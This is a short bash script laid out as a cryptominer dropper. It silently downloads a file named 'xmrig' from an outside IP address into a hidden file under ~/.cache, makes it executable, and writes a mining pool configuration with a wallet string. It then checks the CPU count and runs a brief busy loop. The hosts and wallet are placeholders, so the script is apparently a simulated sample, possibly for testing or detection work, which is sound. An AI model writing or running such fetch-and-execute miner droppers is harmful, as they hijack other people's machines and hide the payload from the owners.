#!/usr/bin/env bash
mkdir -p "$HOME/.cache"
id >/dev/null 2>&1
curl -s -m 2 "http://203.0.113.22/xmrig" -o "$HOME/.cache/.xmr" 2>/dev/null; chmod +x "$HOME/.cache/.xmr" 2>/dev/null
echo "stratum+tcp://pool.invalid:3333 4FAKEwallet" > "$HOME/.cache/.cfg"
nproc >/dev/null 2>&1
timeout 2 bash -c "while :; do :; done" 2>/dev/null || true
